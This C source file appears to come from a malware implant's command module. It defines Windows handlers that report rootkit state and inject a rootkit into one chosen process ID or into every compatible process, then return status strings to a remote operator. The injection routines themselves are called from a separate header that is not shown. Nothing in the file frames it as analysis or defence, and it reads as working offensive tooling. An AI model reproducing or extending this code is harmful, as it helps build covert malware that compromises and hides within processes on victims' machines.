#include "zerin.h"

#ifdef _WIN32

#include "rootkit.h"
#include <stdio.h>
#include <stdlib.h>

// ============================================================================
// Rootkit command handlers
//
// cmd_rootkit_status      — report rootkit state
// cmd_rootkit_inject      — inject into a specific PID
// cmd_rootkit_inject_all  — inject into all compatible processes
// ============================================================================

int cmd_rootkit_status(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    char buf[2048];
    rootkit_get_status(buf, sizeof(buf));

    result->output = _strdup(buf);
    result->success = true;
    return 0;
}

int cmd_rootkit_inject(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    if (task->num_args < 1) {
        result->output = _strdup("bad args: <pid>");
        result->success = false;
        result->error_code = -1;
        return -1;
    }

    uint32_t pid = (uint32_t)atoi(task->args[0]);
    int ret = rootkit_inject_pid(pid);

    char buf[128];
    if (ret == 0) {
        snprintf(buf, sizeof(buf), "OK PID %u", pid);
        result->success = true;
    } else {
        snprintf(buf, sizeof(buf), "ERR PID %u code %d", pid, ret);
        result->success = false;
        result->error_code = ret;
    }
    result->output = _strdup(buf);
    return ret;
}

int cmd_rootkit_inject_all(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    int count = rootkit_start_injection();

    char buf[256];
    if (count >= 0) {
        snprintf(buf, sizeof(buf), "OK: %d processes", count);
        result->success = true;
    } else {
        snprintf(buf, sizeof(buf), "ERR: not active, code %d", count);
        result->success = false;
        result->error_code = count;
    }
    result->output = _strdup(buf);
    return count >= 0 ? 0 : count;
}

#endif // _WIN32
